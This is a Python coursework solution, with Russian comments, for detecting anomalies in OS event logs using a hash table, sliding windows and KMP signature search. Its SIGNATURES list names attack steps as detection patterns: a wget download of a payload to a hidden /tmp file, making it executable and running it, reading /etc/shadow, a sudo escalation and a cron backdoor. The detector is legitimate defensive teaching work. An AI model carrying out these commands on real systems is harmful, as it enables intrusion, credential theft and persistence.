#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра»).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — дата и время события в формате ISO 8601, строки упорядочены
по времени. При чтении время переводится в секунды от первого события.
Журнал и файл-ответ своего варианта:
    python scripts/generate_data.py --variant N --only logs

Запуск из корня репозитория:
    python COMPLETED-CASE-03/case-03-astra-log-anomalies.py --variant N --log <журнал.csv>
Для итоговой верификации указать --answers <файл-ответ.json>.
"""

from __future__ import annotations

import argparse
import csv
import json
import math
import random
import statistics
import time
from collections import Counter
from collections.abc import Sequence
from datetime import datetime
from pathlib import Path

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]
Key = tuple[str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)
BURST_TYPES = ("login", "net_conn", "exec")
BURST_THRESHOLD = 10

SIGNATURES = [
    "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
    "cmd=chmod +x /tmp/.cache.bin",
    "cmd=/tmp/.cache.bin",
    "path=/etc/shadow",
    "target=root method=sudo-misconfig",
    "path=/etc/cron.d/backdoor",
]

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------

P = 31


def poly_hash(key: Key, mod: int) -> int:
    """Полиномиальный хеш ключа-пары по схеме Горнера из ЛР 8."""
    h = 0
    for char in "\0".join(key):
        h = (h * P + ord(char)) % mod
    return h


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Каждый ключ уникален и лежит в цепочке своего бакета;
    число элементов равно сумме длин цепочек.
    """

    MAX_LOAD_FACTOR = 0.75

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[Key, int]]] = [[] for _ in range(capacity)]

    def _index(self, key: Key) -> int:
        """Индекс бакета для ключа при текущей ёмкости."""
        return poly_hash(key, self.capacity)

    def put(self, key: Key, value: int) -> None:
        """Вставить пару или обновить значение существующего ключа."""
        bucket = self.buckets[self._index(key)]
        for i, (stored_key, _) in enumerate(bucket):
            if stored_key == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.size / self.capacity > self.MAX_LOAD_FACTOR:
            self._rehash()

    def get(self, key: Key, default: int | None = None) -> int | None:
        """Вернуть значение по ключу или default, если ключа нет."""
        bucket = self.buckets[self._index(key)]
        for stored_key, value in bucket:
            if stored_key == key:
                return value
        return default

    def _rehash(self) -> None:
        """Удвоить число бакетов и заново распределить все пары."""
        new_capacity = 2 * self.capacity
        new_buckets: list[list[tuple[Key, int]]] = [[] for _ in range(new_capacity)]
        for bucket in self.buckets:
            for key, value in bucket:
                index = poly_hash(key, new_capacity)
                new_buckets[index].append((key, value))
        self.buckets = new_buckets
        self.capacity = new_capacity

    def items(self) -> list[tuple[Key, int]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        return [item for bucket in self.buckets for item in bucket]


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Возвращает список записей (float, str, str, str) в порядке файла.
    Время записи — секунды от первого события.
    """
    records: list[Record] = []
    origin = None
    with open(path, encoding="utf-8", newline="") as file:
        reader = csv.reader(file, delimiter=";")
        next(reader, None)  # пропускаем заголовок
        for timestamp, process, event_type, details in reader:
            event_time = datetime.fromisoformat(timestamp)
            if origin is None:
                origin = event_time
            seconds = (event_time - origin).total_seconds()
            records.append((seconds, process, event_type, details))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Ожидаемое время O(n) при ограниченной длине ключей.
    """
    table = HashTable()
    for _timestamp, process, event_type, _details in records:
        key = (process, event_type)
        count = table.get(key)
        table.put(key, 1 if count is None else count + 1)
    return table


def burst_windows(
    records: list[Record], event_type: str, window: float, threshold: int
) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа
    больше threshold.

    Контракт (ему же следует наивный эталон _naive_burst_windows): левой
    границей окна поочерёдно берётся каждое событие типа event_type; если
    число таких событий в окне превышает threshold, в результат добавляется
    (t_начала, t_конца, счётчик). Журнал упорядочен по времени.

    Фильтрация и движение двух указателей занимают O(n) времени.
    """
    times = [timestamp for timestamp, _, event, _ in records if event == event_type]
    result: list[tuple[float, float, int]] = []
    left = right = 0

    while left < len(times):
        start = times[left]
        end = start + window
        while right < len(times) and times[right] < end:
            right += 1
        count = right - left

        # Одинаковые метки задают одинаковые окна, включая все события в start.
        while left < len(times) and times[left] == start:
            if count > threshold:
                result.append((start, end, count))
            left += 1

    return result


def find_bursts(
    records: list[Record], event_types: Sequence[str], threshold: int
) -> dict[str, list[tuple[float, float, int]]]:
    """Найти всплесковые окна для всех контролируемых типов событий."""
    return {
        event_type: burst_windows(records, event_type, WINDOW, threshold)
        for event_type in event_types
    }


def burst_event_lines(
    records: list[Record], windows_by_type: dict[str, list[tuple[float, float, int]]]
) -> set[int]:
    """Номера строк нужного типа внутри окон, упорядоченных по времени."""
    found: set[int] = set()
    window_indices = dict.fromkeys(windows_by_type, 0)
    for line, (timestamp, _, event_type, _) in enumerate(records):
        windows = windows_by_type.get(event_type)
        if not windows:
            continue
        index = window_indices[event_type]
        while index < len(windows) and timestamp >= windows[index][1]:
            index += 1
        window_indices[event_type] = index
        if index < len(windows) and windows[index][0] <= timestamp:
            found.add(line)
    return found


def prefix_function(pattern: str) -> list[int]:
    """Префикс-функция из ЛР 7: длины наибольших собственных префиксов-суффиксов."""
    m = len(pattern)
    pi = [0] * m
    k = 0
    for i in range(1, m):
        while True:
            if pattern[i] == pattern[k]:
                k += 1
                break
            if k == 0:
                break
            k = pi[k - 1]
        pi[i] = k
    return pi


def find_all(text: str, pattern: str, pi: list[int] | None = None) -> list[int]:
    """КМП из ЛР 7: все позиции вхождений, включая перекрывающиеся.

    Время O(len(text) + len(pattern)), с готовой pi — O(len(text)).
    """
    m = len(pattern)
    if m == 0 or m > len(text):
        return []

    if pi is None:
        pi = prefix_function(pattern)
    occurrences: list[int] = []
    k = 0
    for i, char in enumerate(text):
        while True:
            if char == pattern[k]:
                k += 1
                break
            if k == 0:
                break
            k = pi[k - 1]
        if k == m:
            occurrences.append(i - m + 1)
            k = pi[m - 1]

    return occurrences


def find_signatures(
    records: list[Record], signatures: list[str]
) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Возвращает список (номер строки журнала с нуля, сигнатура, позиция
    вхождения в details), в порядке просмотра журнала. Использует find_all.
    """
    prepared = [(signature, prefix_function(signature)) for signature in signatures]
    result: list[tuple[int, str, int]] = []
    for line, (_, _, _, details) in enumerate(records):
        for signature, pi in prepared:
            for position in find_all(details, signature, pi):
                result.append((line, signature, position))
    return result


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала с внедрёнными
    аномалиями (для итоговой верификации детектора, не для разработки!)."""
    with open(path, encoding="utf-8") as file:
        answers = json.load(file)

    positions: set[int] = set()
    for burst in answers["bursts"]:
        positions.update(range(burst["start_index"], burst["end_index"] + 1))
    for signature in answers["signatures"]:
        positions.update(signature["indices"])
    return positions


def detector_metrics(
    found_lines: set[int], answer_lines: set[int]
) -> tuple[float, float]:
    """Точность и полнота детектора по файлу-ответу.

    precision = TP / (TP + FP), recall = TP / (TP + FN); при пустом
    множестве found_lines точность считается равной 0.0 (аналогично
    полнота при пустом answer_lines). Возвращает (precision, recall).
    """
    tp = len(found_lines & answer_lines)
    precision = tp / len(found_lines) if found_lines else 0.0
    recall = tp / len(answer_lines) if answer_lines else 0.0
    return precision, recall


def report_metrics(
    records: list[Record], found_lines: set[int], answer_lines: set[int]
) -> None:
    """Вывести метрики и записи с ложными срабатываниями или пропусками."""
    if any(line < 0 or line >= len(records) for line in answer_lines):
        raise ValueError("Файл-ответ содержит номера строк вне журнала")

    tp = len(found_lines & answer_lines)
    fp = found_lines - answer_lines
    fn = answer_lines - found_lines
    precision, recall = detector_metrics(found_lines, answer_lines)
    print(f"\nЭталонных аномальных записей: {len(answer_lines)}")
    print(f"Обнаруженных аномальных записей: {len(found_lines)}")
    print(f"TP={tp}, FP={len(fp)}, FN={len(fn)}")
    print(f"Precision: {precision:.6f} ({precision:.2%})")
    print(f"Recall: {recall:.6f} ({recall:.2%})")
    for name, lines in (("Ложные срабатывания", fp), ("Пропущенные аномалии", fn)):
        print(f"{name}: {len(lines)}")
        for line in sorted(lines):
            timestamp, process, event_type, details = records[line]
            print(f"{line};{timestamp};{process};{event_type};{details}")


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    if not pattern:
        return []
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(
    records: list[Record], event_type: str, window: float, threshold: int
) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def expect(condition: bool, message: str) -> None:
    """Сообщить об ошибке проверки, в том числе при запуске с -O."""
    if not condition:
        raise AssertionError(message)


def check_invariants(table: HashTable) -> None:
    """Проверить размещение, уникальность и число ключей."""
    seen: set[Key] = set()
    expect(table.capacity == len(table.buckets), "неверная ёмкость")
    for i, bucket in enumerate(table.buckets):
        for key, _value in bucket:
            expect(poly_hash(key, table.capacity) == i, "ключ не в своём бакете")
            expect(key not in seen, "повторяющийся ключ")
            seen.add(key)
    expect(len(seen) == table.size, "неверное число ключей")
    expect(table.size / table.capacity <= table.MAX_LOAD_FACTOR, "пропущен rehash")


def check_frequencies(records: list[Record], table: HashTable) -> None:
    """Сверить частоты с Counter и проверить инварианты таблицы."""
    reference = Counter((process, event_type) for _, process, event_type, _ in records)
    check_invariants(table)
    items = table.items()
    expect(dict(items) == reference, "частоты отличаются от Counter")
    expect(sum(count for _, count in items) == len(records), "неверная сумма частот")


def self_check_frequencies(seed: int) -> None:
    """Граничные и случайные случаи для таблицы и подсчёта частот."""
    table = HashTable()
    first, second = ("log", "exec"), ("gol", "exec")
    expect(table.get(first) is None, "ошибка поиска отсутствующего ключа")
    expect(table.get(first, 0) == 0, "неверное значение по умолчанию")
    expect(
        poly_hash(first, table.capacity) == poly_hash(second, table.capacity),
        "нет коллизии",
    )
    table.put(first, 1)
    table.put(second, 2)
    table.put(first, 3)
    expect(table.get(first) == 3 and table.get(second) == 2, "ошибка в цепочке")
    expect(table.size == 2, "обновление создало дубликат")
    check_invariants(table)

    # 500 вставок и обновлений, в том числе несколько рехеширований.
    rng = random.Random(seed)
    table = HashTable()
    reference: dict[Key, int] = {}
    expected_capacity = table.capacity
    for _ in range(500):
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        table.put(key, value)
        if len(reference) / expected_capacity > table.MAX_LOAD_FACTOR:
            expected_capacity *= 2
        expect(table.capacity == expected_capacity, "неверный порог rehash")
        expect(table.get(key) == value, "неверное значение")
        expect(dict(table.items()) == reference, "расхождение с dict")
        check_invariants(table)

    # Пустой журнал, одна запись, повторения и различающиеся пары ключей.
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "sshd", "EXEC", "job=backup"),
        (4.0, "cron", "EXEC", "job=backup"),
    ]
    for records in ([], demo[:1], [demo[0]] * 100, demo):
        check_frequencies(records, event_frequencies(records))

    for _ in range(200):
        records = [
            (float(i), f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}", "")
            for i in range(rng.randint(0, 200))
        ]
        check_frequencies(records, event_frequencies(records))
    print("self_check_frequencies: OK")


def self_check_windows(seed: int) -> None:
    """Сверить скользящее окно с наивным эталоном на малых журналах."""
    burst = [(float(i), "sshd", "login", "") for i in range(6)]
    quiet = [(100.0 + 20.0 * i, "sshd", "login", "") for i in range(4)]
    boundary = [
        (0.0, "sshd", "login", ""),
        (0.0, "bash", "login", ""),
        (4.0, "sshd", "login", ""),
        (9.0, "sshd", "exec", ""),
        (10.0, "sshd", "login", ""),
        (10.0, "bash", "login", ""),
    ]
    cases = [
        ([], 3, []),
        (burst[:1], 1, []),
        (burst[:1], 0, [(0.0, 10.0, 1)]),
        (quiet, 1, []),
        (burst + quiet, 4, [(0.0, 10.0, 6), (1.0, 11.0, 5)]),
        (boundary, 2, [(0.0, 10.0, 3), (0.0, 10.0, 3), (4.0, 14.0, 3)]),
    ]
    for records, threshold, expected in cases:
        result = burst_windows(records, "login", WINDOW, threshold)
        expect(result == expected, "ошибка на граничном случае окна")
        expect(
            result == _naive_burst_windows(records, "login", WINDOW, threshold),
            "расхождение с наивным эталоном окна",
        )
    expect(burst_windows(boundary, "logout", WINDOW, 0) == [], "тип отсутствует")

    rng = random.Random(seed)
    for _ in range(200):
        records = []
        timestamp = 0.0
        for _ in range(rng.randint(0, 100)):
            timestamp += rng.randint(0, 5)
            records.append((timestamp, "sshd", rng.choice(BURST_TYPES), ""))
        event_type = rng.choice(BURST_TYPES)
        window = rng.choice((1.0, 5.0, WINDOW))
        threshold = rng.randint(0, 8)
        expect(
            burst_windows(records, event_type, window, threshold)
            == _naive_burst_windows(records, event_type, window, threshold),
            "расхождение с наивным эталоном на случайном журнале",
        )
    print("self_check_windows: OK")


def check_signatures(
    records: list[Record], signatures: list[str], found: list[tuple[int, str, int]]
) -> None:
    """Сверить строки, сигнатуры и позиции с наивным поиском."""
    reference = [
        (line, signature, position)
        for line, (_, _, _, details) in enumerate(records)
        for signature in signatures
        for position in _naive_substring_positions(details, signature)
    ]
    expect(found == reference, "расхождение со str.find")


def self_check_signatures(seed: int) -> None:
    """Проверить префикс-функцию и КМП на граничных и случайных случаях."""
    expect(prefix_function("ababaca") == [0, 0, 1, 2, 3, 0, 1], "ошибка pi")
    expect(prefix_function("aaaa") == [0, 1, 2, 3], "ошибка pi для повторений")
    expect(prefix_function("") == [], "ошибка pi пустого шаблона")

    cases = [
        ("", "a", []),
        ("abc", "", []),
        ("ab", "aba", []),
        ("abc", "abc", [0]),
        ("abc", "x", []),
        ("aaaaa", "a", [0, 1, 2, 3, 4]),
        ("aaaaa", "aaa", [0, 1, 2]),
        ("abababa", "aba", [0, 2, 4]),
        ("шашаша", "шаша", [0, 2]),
    ]
    for text, pattern, expected in cases:
        expect(find_all(text, pattern) == expected, "ошибка граничного случая КМП")
        expect(
            find_all(text, pattern) == _naive_substring_positions(text, pattern),
            "ошибка КМП",
        )

    text = "abababa segfault at 0xdead segfault"
    records: list[Record] = [
        (0.0, "kernel", "MSG", text),
        (1.0, "segfault", "aba", "aaaaa"),
    ]
    signatures = ["aba", "segfault", "aaa", "нет такой строки", ""]
    found = find_signatures(records, signatures)
    expected_matches = [
        (0, "aba", 0),
        (0, "aba", 2),
        (0, "aba", 4),
        (0, "segfault", 8),
        (0, "segfault", 27),
        (1, "aaa", 0),
        (1, "aaa", 1),
        (1, "aaa", 2),
    ]
    expect(
        found == expected_matches, "ошибка поиска нескольких сигнатур по полю details"
    )
    check_signatures(records, signatures, found)
    expect(find_signatures([], signatures) == [], "ошибка пустого журнала")
    expect(find_signatures(records, []) == [], "ошибка пустого набора сигнатур")

    rng = random.Random(seed)
    for _ in range(200):
        alphabet = rng.choice(("ab", "abc123=/._- "))
        text = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 100)))
        pattern = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 15)))
        if text and rng.randrange(2):
            start = rng.randrange(len(text))
            pattern = text[start : start + rng.randint(1, 15)]
        expected = _naive_substring_positions(text, pattern)
        expect(
            find_all(text, pattern) == expected,
            "расхождение КМП на случайном тексте",
        )
        expect(
            find_all(text, pattern, prefix_function(pattern)) == expected,
            "расхождение КМП с готовой pi",
        )
    print("self_check_signatures: OK")


def self_check(seed: int) -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    self_check_frequencies(seed)
    self_check_windows(seed)
    self_check_signatures(seed)

    records: list[Record] = [
        (0.0, "sshd", "login", ""),
        (0.0, "sshd", "exec", ""),
        (1.0, "bash", "login", ""),
        (10.0, "sshd", "login", ""),
        (11.0, "sshd", "exec", ""),
        (13.0, "sshd", "login", ""),
        (14.0, "bash", "exec", ""),
        (20.0, "sshd", "login", ""),
    ]
    windows = {
        "login": [(0.0, 10.0, 2), (0.0, 10.0, 2), (1.0, 11.0, 2)],
        "exec": [(11.0, 21.0, 2)],
    }
    expect(burst_event_lines(records, windows) == {0, 2, 3, 4, 6}, "ошибка строк окон")
    expect(burst_event_lines(records, {}) == set(), "ошибка пустого набора окон")

    expect(detector_metrics({1, 2, 3}, {2, 3, 4}) == (2 / 3, 2 / 3), "ошибка метрик")
    expect(detector_metrics({1, 2}, {1}) == (0.5, 1.0), "ошибка при FP")
    expect(detector_metrics({1}, {1, 2}) == (1.0, 0.5), "ошибка при FN")
    expect(detector_metrics({1}, {1}) == (1.0, 1.0), "ошибка полного совпадения")
    for found, answer in ((set(), {1}), ({1}, set()), (set(), set())):
        expect(
            detector_metrics(found, answer) == (0.0, 0.0), "ошибка пустого множества"
        )
    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5
SIZES = (1_000, 3_000, 10_000, 30_000, 100_000)


def bench(fn, *args) -> list[float]:
    """Время выполнения fn(*args) в секундах по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return times


def plot_benchmark_results(
    sizes: list[int], results: dict[str, list[float]], variant: int
) -> None:
    """График медианного времени в обеих логарифмических шкалах."""
    from matplotlib import pyplot as plt

    fig, ax = plt.subplots(figsize=(8.5, 5), layout="constrained")
    reference_start = min(times[0] for times in results.values()) / 2
    reference = [reference_start * n / sizes[0] for n in sizes]
    ax.loglog(sizes, reference, "--", color="gray", label="O(n)")
    for name, times in results.items():
        ax.loglog(sizes, times, marker="o", label=name)
    ax.set_xticks(sizes, [str(n) for n in sizes])
    ax.set_xlabel("Число записей n")
    ax.set_ylabel("Медиана времени, с")
    ax.set_title(f"Время этапов детектора · вариант {variant}")
    ax.grid(which="both", alpha=0.25)
    ax.legend()

    plot_dir = Path(__file__).resolve().with_name("plots")
    plot_dir.mkdir(exist_ok=True)
    fig.savefig(plot_dir / f"case03_variant{variant}_benchmark.png", dpi=150)
    plt.close(fig)


def run_benchmarks(
    records: list[Record],
    event_types: Sequence[str],
    threshold: int,
    signatures: list[str],
    variant: int,
) -> None:
    """Замеры каждого этапа детектора на префиксах одного журнала."""
    sizes = [n for n in SIZES if n <= len(records)]
    if not sizes:
        if not records:
            raise ValueError("Пустой журнал: замеры невозможны")
        sizes = [len(records)]
    stages = (
        ("Частоты", event_frequencies, ()),
        ("Скользящее окно", find_bursts, (event_types, threshold)),
        ("КМП", find_signatures, (signatures,)),
    )
    results = {name: [] for name, _, _ in stages}
    print(f"Вариант {variant}, прогрев: 1, повторы: {REPEATS}")
    for n in sizes:
        prefix = records[:n]
        print(f"\nn={n}:")
        for name, operation, parameters in stages:
            times = bench(operation, prefix, *parameters)
            median = statistics.median(times)
            results[name].append(median)
            runs = ", ".join(f"{value:.6f}" for value in times)
            print(f"  {name}: median={median:.6f} c, runs=[{runs}]")

    if len(sizes) > 1:
        log_sizes = [math.log(n) for n in sizes]
        print("\nНаклон графика log-log:")
        for name, medians in results.items():
            slope = statistics.linear_regression(
                log_sizes, [math.log(t) for t in medians]
            ).slope
            print(f"  {name}: {slope:.3f}")
    plot_benchmark_results(sizes, results, variant)


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    """Запуск детектора, бенчмарка или итоговой верификации."""
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", required=True, help="путь к CSV-журналу")
    ap.add_argument("--answers", help="путь к JSON-файлу-ответу для итоговой сверки")
    ap.add_argument("--event-type", nargs="+", default=BURST_TYPES, help="типы событий")
    ap.add_argument(
        "--threshold", type=int, default=BURST_THRESHOLD, help="порог всплеска"
    )
    ap.add_argument("--signature", nargs="+", default=SIGNATURES, help="сигнатуры")
    ap.add_argument(
        "--benchmark-only", action="store_true", help="только замеры этапов"
    )
    args = ap.parse_args()
    records = parse_log(args.log)
    self_check(30 + args.variant)
    if args.benchmark_only:
        run_benchmarks(
            records, args.event_type, args.threshold, args.signature, args.variant
        )
        return
    frequencies = event_frequencies(records)
    check_frequencies(records, frequencies)
    print(f"Вариант {args.variant}. Записей: {len(records)}")
    print(f"Различных пар (process, event_type): {frequencies.size}")
    print("process;event_type;count")
    for (process, event_type), count in sorted(frequencies.items()):
        print(f"{process};{event_type};{count}")
    print("Сверка с Counter: OK")

    print(f"\nВсплесковые окна: {WINDOW:g} с, число событий > {args.threshold}")
    windows_by_type = find_bursts(records, args.event_type, args.threshold)
    for event_type, windows in windows_by_type.items():
        print(f"{event_type}: {len(windows)} окон")
        for start, end, count in windows:
            print(f"{start};{end};{count}")

    found = find_signatures(records, args.signature)
    check_signatures(records, args.signature, found)
    print(f"\nСигнатурные аномалии: {len(found)} вхождений")
    print("line;signature;position")
    for line, signature, position in found:
        print(f"{line};{signature};{position}")
    print("Сверка со str.find: OK")

    if args.answers:
        burst_lines = burst_event_lines(records, windows_by_type)
        signature_lines = {line for line, _, _ in found}
        found_lines = burst_lines | signature_lines
        answer_lines = load_answer_positions(args.answers)
        report_metrics(records, found_lines, answer_lines)


if __name__ == "__main__":
    main()
